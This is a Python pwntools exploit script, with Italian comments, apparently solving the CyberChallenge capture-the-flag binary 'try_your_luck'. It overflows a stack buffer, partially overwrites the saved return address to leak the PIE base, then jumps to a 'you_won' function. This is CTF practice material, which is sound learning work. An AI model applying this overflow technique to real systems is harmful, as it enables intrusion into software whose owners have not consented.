#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template try_your_luck
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'try_your_luck')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak main
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     amd64-64-little
# RELRO:      Full RELRO
# Stack:      No canary found
# NX:         NX enabled
# PIE:        PIE enabled
# Stripped:   No

main_offset = 0x0000000000000942 # Offset del main dalla base
ret2main_offset = 0x00000000000096E # Offset del punto di ritorno della funzione game() al main
main_base_offset_from_ret2main = ret2main_offset - main_offset  # Distanza dal punto di ritorno al main fino alla base del main
game_offset = 0x0000000000000a47
you_won_offset = 0x000000000000083a

offset = 32

payload = flat(
    b"A"*offset + b"A"*8 + b"\x42"
)
'''
Mettendo b"\x42" sto sovrascrivendo l'ultimo byte del registro RIP (che salvato in little endian è il primo quindi) in modo da dire "sostituisci il byte '6E' con '42' (che è l'offset dell'inizio del main), in modo da dirgli di farmi tornare all'inizio del main per continuare l'attacco
'''

io = start()

# io = remote("luck.challs.cyberchallenge.it", 9133)

io.sendafter(b"Hi, what's your name? ", payload)

print(io.recvuntil(b"Let's see if you're lucky AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"))



new_return_raw = io.recvuntil(b"...\n", drop=True)

main_add = u64(new_return_raw.ljust(8,b"\x00"))

main_add_hex = hex(main_add)

print(f"Il nuovo indirizzo di ritorno è (nonchè base del main): {main_add_hex}")

ELF_base = main_add - main_offset

you_won_add = ELF_base + you_won_offset

payload = flat(
    b"A"*offset + b"A"*8,
    you_won_add
)


io.sendafter(b"Hi, what's your name? ", payload)

io.interactive()

